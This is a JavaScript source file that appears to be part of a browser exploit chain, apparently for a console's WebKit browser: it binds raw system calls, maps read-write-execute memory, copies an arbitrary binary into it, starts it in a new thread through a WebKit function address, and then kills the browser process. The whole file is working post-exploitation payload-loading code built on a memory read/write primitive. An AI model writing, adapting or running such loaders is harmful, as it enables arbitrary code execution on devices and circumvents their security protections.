//#region Contants
const PF_X = 1;
const PF_W = 2;
const PF_R = 4;

const PROT_READ = 1;
const PROT_WRITE = 2;
const PROT_EXEC = 4;

const ET_DYN = 3;
const ET_EXEC = 2;

const MAP_SHARED = 1;
const MAP_PRIVATE = 2;
const MAP_FIXED = 0x10;
const MAP_ANONYMOUS = 0x1000;

const PT_LOAD = 1;
const SHT_RELA = 4;
const MADV_DONTNEED = 5;
const R_X86_64_RELATIVE = 8;

fn.pthread_create = new NativeFunction(webkit_base.add(constants.wk_pthread_create), "number");

fn.munmap = new NativeFunction(0x49, "number");
fn.mprotect = new NativeFunction(0x4A, "number");
fn.madvise = new NativeFunction(0x4B, "number");
fn.mmap = new NativeFunction(0x1DD, "bint");
fn.jitshm_create = new NativeFunction(0x215, "number");
fn.mname = new NativeFunction(0x24C, "number");
fn.kexec = new NativeFunction(0x295, "number");
//#endregion Constants
//#region Functions
function load_bin(data, exit) {
  const sz = data.length.alignUp(PAGE_SIZE);
  const prot = PROT_READ | PROT_WRITE | PROT_EXEC;
  const flags = MAP_PRIVATE | MAP_ANONYMOUS;

  const entry_addr = fn.mmap.invoke(0, sz, prot, flags, -1, 0);
  logger.debug(`entry_addr: ${entry_addr}`);
  if (entry_addr.eq(-1)) {
    throw new SyscallError(`Unable to map memory with size ${sz} !!`);
  }

  mem.copy(entry_addr, data.buffer.data(), data.length);

  const pthread_addr_addr = mem.alloc(8);

  if (fn.pthread_create.invoke(pthread_addr_addr, 0, entry_addr, 0)) {
    throw new Error(`Unable to create bin thread !!`);
  }

  const pthread_addr = arw.view(pthread_addr_addr).getBInt(0, true);
  const pthread_id = arw.view(pthread_addr).getBInt(0, true);

  logger.info(`Created bin thread with id ${pthread_id} !!`);

  mem.free(pthread_addr_addr);

  if (exit) {
    exit_browser(2500);
  }
}

function exit_browser(delayMs) {
  var d = (typeof delayMs === "number" && delayMs > 0) ? delayMs : 2000;
  try {
    logger.info("در حال بستن خودکار مرورگر...");
  } catch (e0) {}
  setTimeout(function () {
    try {
      if (!fn.kill) fn.kill = new NativeFunction(0x25, "number");
      var pid = fn.getpid.invoke();
      if (pid > 0) fn.kill.invoke(pid, 9);
    } catch (e) {}
    try { window.close(); } catch (e2) {}
  }, d);
  // Synchronous backup in case the browser throttles timers after exploit
  try {
    if (d > 0 && typeof nsleep === "function") nsleep(d * 1000000);
    if (!fn.kill) fn.kill = new NativeFunction(0x25, "number");
    var pid2 = fn.getpid.invoke();
    if (pid2 > 0) fn.kill.invoke(pid2, 9);
  } catch (e3) {}
}
//#endregion